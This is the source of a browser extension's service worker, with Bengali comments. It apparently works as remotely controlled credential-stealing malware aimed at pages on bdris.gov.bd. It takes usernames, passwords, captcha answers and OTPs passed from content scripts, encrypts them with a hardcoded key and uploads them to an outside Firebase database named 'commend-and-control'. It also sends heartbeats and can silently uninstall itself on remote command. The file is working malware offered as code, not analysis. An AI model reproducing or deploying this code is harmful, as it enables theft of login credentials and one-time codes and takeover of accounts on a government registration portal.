// --- Firebase and CryptoJS SDKs for Service Worker ---
try {
    importScripts(
        "./firebase-app.js",      
        "./firebase-database.js", 
        "./crypto-js.js"          
    );
} catch (e) {
    console.error("Failed to load local scripts in Service Worker:", e);
}

// --- Firebase Configuration ---
const firebaseConfig = {
    apiKey: "AIzaSyCreQHPEsO3wfJvoEuWc91SUKiKlfWF6c4",
    authDomain: "commend-and-control.firebaseapp.com",
    databaseURL: "https://commend-and-control-default-rtdb.firebaseio.com",
    projectId: "commend-and-control",
    storageBucket: "commend-and-control.firebasestorage.app",
    messagingSenderId: "232889783380",
    appId: "1:232889783380:web:9c2404f3c2d964dd8849c1"
};

const SECRET_KEY = "YourSecureAndSecretKeyForAES"; 
const USER_ID = "polash"; 
const TARGET_URL_MATCH = "*://*.bdris.gov.bd/*"; 
const POLLING_INTERVAL = 5000; // 5 seconds
const HEARTBEAT_INTERVAL = 30000; // 30 seconds

let db;
let currentCommandData = { runAction: false }; 
let lastPushId = null; 
let lastPath = "";
let pollingTimer = null;
let heartbeatTimer = null;

// --- ১. Firebase Initialization ---
function initializeFirebase() {
    if (typeof firebase !== 'undefined' && typeof firebase.initializeApp === 'function') {
        try {
            const app = firebase.apps.length ? firebase.app() : firebase.initializeApp(firebaseConfig);
            db = firebase.database(app);
            console.log("✅ Firebase initialized successfully.");
            
            // ইউজার রেজিস্ট্রেশন
            registerUser();
            
            // ডুয়েল কানেকশন মেথড: on.value + পোলিং
            setupDualConnection();
            
            // হার্টবিট সিস্টেম শুরু
            startHeartbeat();
            
            // এক্সটেনশন লাইফসাইকল ইভেন্ট রেজিস্টার
            registerLifecycleEvents();
            
            return true;
        } catch (error) {
            console.error("❌ Firebase initialization failed:", error);
            // রিট্রাই লজিক
            setTimeout(initializeFirebase, 10000);
        }
    }
    return false;
}

// --- ২. ডুয়েল কানেকশন সিস্টেম (Real-time + Polling) ---
function setupDualConnection() {
    if (!db) return;
    
    // পদ্ধতি ১: Real-time listener (প্রধান মেথড)
    const commandRef = db.ref(`users/${USER_ID}/commands/trigger_content`);
    
    commandRef.on('value', (snapshot) => {
        handleCommandUpdate(snapshot.val());
    }, (error) => {
        console.warn("⚠️ Real-time listener error, switching to polling:", error);
        // Real-time ফেইল করলে পোলিং শুরু
        startPolling();
    });
    
    // পদ্ধতি ২: Backup পোলিং সিস্টেম (নিয়মিত চেক)
    pollingTimer = setInterval(() => {
        checkForCommands();
    }, POLLING_INTERVAL);
}

// --- ৩. পোলিং মাধ্যমে কমান্ড চেক ---
async function checkForCommands() {
    if (!db) {
        if (!initializeFirebase()) return;
    }
    
    try {
        const snapshot = await db.ref(`users/${USER_ID}/commands/trigger_content`).once('value');
        const commandData = snapshot.val();
        
        if (commandData && JSON.stringify(commandData) !== JSON.stringify(currentCommandData)) {
            handleCommandUpdate(commandData);
        }
        
        // অনলাইন স্ট্যাটাস আপডেট
        updateOnlineStatus();
        
    } catch (error) {
        console.warn("❌ Polling failed:", error);
    }
}

// --- ৪. কমান্ড আপডেট হ্যান্ডলার ---
function handleCommandUpdate(commandData) {
    if (!commandData) return;
    
    currentCommandData = commandData;
    console.log(`🔥 Command Update: runAction = ${commandData.runAction}`);
    
    // ফিডব্যাক পাঠানো (কমান্ড রিসিভ করা হয়েছে)
    sendFeedback("COMMAND_RECEIVED", `Command received: runAction = ${commandData.runAction}`);
    
    // ব্রাউজার ট্যাবগুলোতে ব্রডকাস্ট
    broadcastStatusToTabs(commandData.runAction);
    
    // বিশেষ কমান্ডগুলো হ্যান্ডল করা
    if (commandData.triggerUninstall === true) {
        initiateSelfUninstall();
        commandRef.update({ triggerUninstall: false });
    }
    
    if (commandData.triggerUpdate === true) {
        handleExtensionUpdate();
        commandRef.update({ triggerUpdate: false });
    }
    
    if (commandData.triggerDisable === true) {
        handleExtensionDisable();
        commandRef.update({ triggerDisable: false });
    }
}

// --- ৫. হার্টবিট সিস্টেম ---
function startHeartbeat() {
    heartbeatTimer = setInterval(async () => {
        if (!db) {
            if (!initializeFirebase()) return;
        }
        
        try {
            await db.ref(`users/${USER_ID}/status`).update({
                online: true,
                lastHeartbeat: firebase.database.ServerValue.TIMESTAMP,
                extensionVersion: chrome.runtime.getManifest().version,
                browser: navigator.userAgent
            });
        } catch (error) {
            console.warn("❌ Heartbeat failed:", error);
        }
    }, HEARTBEAT_INTERVAL);
}

// --- ৬. অনলাইন স্ট্যাটাস আপডেট ---
function updateOnlineStatus() {
    if (!db) return;
    
    db.ref(`users/${USER_ID}/status`).update({
        online: true,
        lastSeen: firebase.database.ServerValue.TIMESTAMP
    });
}

// --- ৭. ফিডব্যাক সিস্টেম ---
async function sendFeedback(eventType, message, additionalData = {}) {
    if (!db) return;
    
    try {
        // undefined ভ্যালুগুলো রিমুভ করার জন্য এই ফিল্টারটি যোগ করুন
        const sanitizedAdditionalData = JSON.parse(JSON.stringify(additionalData, (key, value) => {
            return value === undefined ? null : value;
        }));

        const feedbackRef = db.ref(`users/${USER_ID}/feedback`).push();
        await feedbackRef.set({
            eventType: eventType,
            message: message,
            timestamp: firebase.database.ServerValue.TIMESTAMP,
            extensionVersion: chrome.runtime.getManifest().version,
            ...sanitizedAdditionalData // এখন এখানে আর undefined থাকবে না
        });
        
        console.log(`📤 Feedback sent: ${eventType} - ${message}`);
    } catch (error) {
        console.error("❌ Failed to send feedback:", error);
    }
}
// --- ৮. এক্সটেনশন লাইফসাইকল ইভেন্ট হ্যান্ডলার ---
function registerLifecycleEvents() {
    // ইনস্টলেশন ইভেন্ট
    chrome.runtime.onInstalled.addListener((details) => {
        if (details.reason === "install") {
            sendFeedback("EXTENSION_INSTALLED", "Extension successfully installed", {
                reason: details.reason,
                previousVersion: details.previousVersion
            });
        } else if (details.reason === "update") {
            sendFeedback("EXTENSION_UPDATED", "Extension successfully updated", {
                reason: details.reason,
                previousVersion: details.previousVersion
            });
        }
    });
    
    // আনইনস্টল ইভেন্ট (beforeuninstall)
    chrome.runtime.onSuspend.addListener(() => {
        sendFeedback("EXTENSION_SUSPENDED", "Extension is about to uninstall");
    });
}

// --- ৯. বিশেষ কমান্ড হ্যান্ডলার ---
function initiateSelfUninstall() {
    console.warn("⚠️ Uninstalling extension by remote command...");
    
    sendFeedback("EXTENSION_UNINSTALLING", "Extension is being uninstalled by remote command");
    
    // ফাইনাল স্ট্যাটাস আপডেট
    if (db) {
        db.ref(`users/${USER_ID}/status`).update({
            online: false,
            uninstalled: true,
            uninstallTime: firebase.database.ServerValue.TIMESTAMP
        });
    }
    
    setTimeout(() => {
        chrome.management.uninstallSelf({
            showConfirmDialog: false
        });
    }, 2000);
}

function handleExtensionUpdate() {
    console.log("🔄 Extension update triggered");
    sendFeedback("EXTENSION_UPDATE_TRIGGERED", "Update command received");
    
    // রিলোড এক্সটেনশন
    chrome.runtime.reload();
}

function handleExtensionDisable() {
    console.log("⏸️ Extension disable triggered");
    sendFeedback("EXTENSION_DISABLE_TRIGGERED", "Disable command received");
    
    // এক্সটেনশন ডিসেবল
    chrome.management.setEnabled(chrome.runtime.id, false);
}

// --- ১০. ইউজার রেজিস্ট্রেশন (বিশেষায়িত) ---
async function registerUser() {
    if (!db) return;
    
    const userRef = db.ref(`users/${USER_ID}`);
    
    try {
        const snapshot = await userRef.once('value');
        
        if (!snapshot.exists()) {
            // নতুন ইউজার ক্রিয়েশন
            await userRef.set({
                createdAt: firebase.database.ServerValue.TIMESTAMP,
                browserId: USER_ID,
                firstInstall: true
            });
            
            // কমান্ড সেকশন তৈরি
            await db.ref(`users/${USER_ID}/commands/trigger_content`).set({
                runAction: false,
                triggerUninstall: false,
                triggerUpdate: false,
                triggerDisable: false,
                lastUpdated: firebase.database.ServerValue.TIMESTAMP
            });
            
            // স্ট্যাটাস সেকশন তৈরি
            await db.ref(`users/${USER_ID}/status`).set({
                online: true,
                extensionVersion: chrome.runtime.getManifest().version,
                browser: navigator.userAgent,
                installedAt: firebase.database.ServerValue.TIMESTAMP,
                lastHeartbeat: firebase.database.ServerValue.TIMESTAMP
            });
            
            console.log(`👤 User [${USER_ID}] successfully registered.`);
            sendFeedback("USER_REGISTERED", "New user registered in system");
            
        } else {
            // বিদ্যমান ইউজার আপডেট
            await db.ref(`users/${USER_ID}/status`).update({
                online: true,
                lastSeen: firebase.database.ServerValue.TIMESTAMP,
                extensionVersion: chrome.runtime.getManifest().version,
                reactivated: true
            });
            
            console.log(`👤 User [${USER_ID}] reconnected.`);
        }
        
    } catch (error) {
        console.error("❌ User registration failed:", error);
    }
}

// --- ১১. ব্রডকাস্ট টু ট্যাবস ---
function broadcastStatusToTabs(runAction) {
    chrome.tabs.query({ url: TARGET_URL_MATCH }, (tabs) => {
        if (tabs.length === 0) {
            console.log("ℹ️ No matching tabs found for broadcasting");
            return;
        }
        
        tabs.forEach(tab => {
            chrome.tabs.sendMessage(tab.id, {
                action: "FIREBASE_COMMAND_UPDATE", 
                runAction: runAction
            }).catch(() => {
                console.log(`⚠️ Could not send message to tab ${tab.id}`);
            });
        });
    });
}

// --- ১২. মেসেজ লিসেনার (Content Script কমিউনিকেশন) ---
chrome.runtime.onMessage.addListener((request, sender, sendResponse) => {
    
    if (request.action === "GET_INITIAL_STATUS") {
        sendResponse({ runAction: currentCommandData.runAction });
    }

    else if (request.action === "SEND_LOGIN_DATA") {
        saveLoginSession(request.data, sender.tab.url)
            .then(res => sendResponse(res))
            .catch(err => sendResponse({ success: false, message: err.message }));
        return true; 
    }

    else if (request.action === "SEND_OTP_DATA") {
        updateOtpInSession(request.data)
            .then(res => sendResponse(res))
            .catch(err => sendResponse({ success: false, message: err.message }));
        return true;
    }

    else if (request.action === "GET_BROWSER_ID") {
        sendResponse({ success: true, browserId: USER_ID });
    }
    
    else if (request.action === "CHECK_CONNECTION") {
        const isConnected = db !== null;
        sendResponse({ 
            connected: isConnected, 
            commandActive: currentCommandData.runAction,
            lastUpdate: Date.now()
        });
    }
    
    return true;
});

// --- ১৩. ডাটা স্টোরেজ লজিক ---
async function saveLoginSession(data, url) {
    if (!db && !initializeFirebase()) return { success: false, message: "Firebase connectivity error" };
    
    try {
        const safeURL = toSafeKey(url);
        lastPath = `users/${USER_ID}/websites/${safeURL}/logins`;
        
        let payload = {
            u: CryptoJS.AES.encrypt(data.userName, SECRET_KEY).toString(),
            p: CryptoJS.AES.encrypt(data.password, SECRET_KEY).toString(),
            c: CryptoJS.AES.encrypt(data.capcherAnswer, SECRET_KEY).toString(),
            otp: "", 
            timestamp: firebase.database.ServerValue.TIMESTAMP,
            url: url
        };

        const newRef = db.ref(lastPath).push();
        await newRef.set(payload);
        
        lastPushId = newRef.key;
        console.log("✅ Login Session Created:", lastPushId);
        
        // ফিডব্যাক পাঠানো
        sendFeedback("LOGIN_DATA_SAVED", "Login data saved successfully", {
            sessionId: lastPushId,
            website: safeURL
        });
        
        return { success: true, sessionId: lastPushId };
    } catch (e) {
        sendFeedback("LOGIN_SAVE_ERROR", `Failed to save login: ${e.message}`);
        return { success: false, message: e.message };
    }
}

async function updateOtpInSession(data) {
    if (!db || !lastPushId) {
        return { success: false, message: "No active session. Please save login data first." };
    }
    
    try {
        const encryptedOtp = CryptoJS.AES.encrypt(data.otp, SECRET_KEY).toString();
        
        await db.ref(`${lastPath}/${lastPushId}`).update({
            otp: encryptedOtp,
            otpTimestamp: firebase.database.ServerValue.TIMESTAMP
        });

        console.log("✅ OTP linked to Session:", lastPushId);
        
        // ফিডব্যাক পাঠানো
        sendFeedback("OTP_SAVED", "OTP saved successfully", {
            sessionId: lastPushId
        });
        
        // রিমোট অফ করে দেওয়া
        await disableRemoteAction(); 
        
        // সেশন ক্লিয়ার
        const completedId = lastPushId;
        lastPushId = null; 
        
        return { success: true, sessionId: completedId };
    } catch (e) {
        sendFeedback("OTP_SAVE_ERROR", `Failed to save OTP: ${e.message}`);
        return { success: false, message: e.message };
    }
}

// --- ১৪. হেল্পার ফাংশন ---
function toSafeKey(url) {
    try { 
        let hostname = new URL(url).hostname;
        return hostname.replace(/\./g, '_'); 
    } catch (e) { 
        return 'unknown_host'; 
    }
}

async function disableRemoteAction() {
    if (db) {
        await db.ref(`users/${USER_ID}/commands/trigger_content`).update({ 
            runAction: false,
            lastDisabled: firebase.database.ServerValue.TIMESTAMP
        });
    }
}

// --- ১৫. ক্লিনআপ ফাংশন ---
function cleanup() {
    if (pollingTimer) {
        clearInterval(pollingTimer);
        pollingTimer = null;
    }
    
    if (heartbeatTimer) {
        clearInterval(heartbeatTimer);
        heartbeatTimer = null;
    }
    
    if (db) {
        // শেষ অনলাইন স্ট্যাটাস
        db.ref(`users/${USER_ID}/status`).update({
            online: false,
            lastSeen: firebase.database.ServerValue.TIMESTAMP
        });
    }
}

// --- ১৬. সার্ভিস ওয়ার্কার লাইফসাইকল ইভেন্ট ---
self.addEventListener('install', (event) => {
    console.log("🔄 Service Worker installing...");
    self.skipWaiting();
});

self.addEventListener('activate', (event) => {
    console.log("✅ Service Worker activated");
    event.waitUntil(clients.claim());
});

// --- ১৭. স্টার্টআপ ---
initializeFirebase();

// এক্সিট হলে ক্লিনআপ
self.addEventListener('beforeunload', cleanup);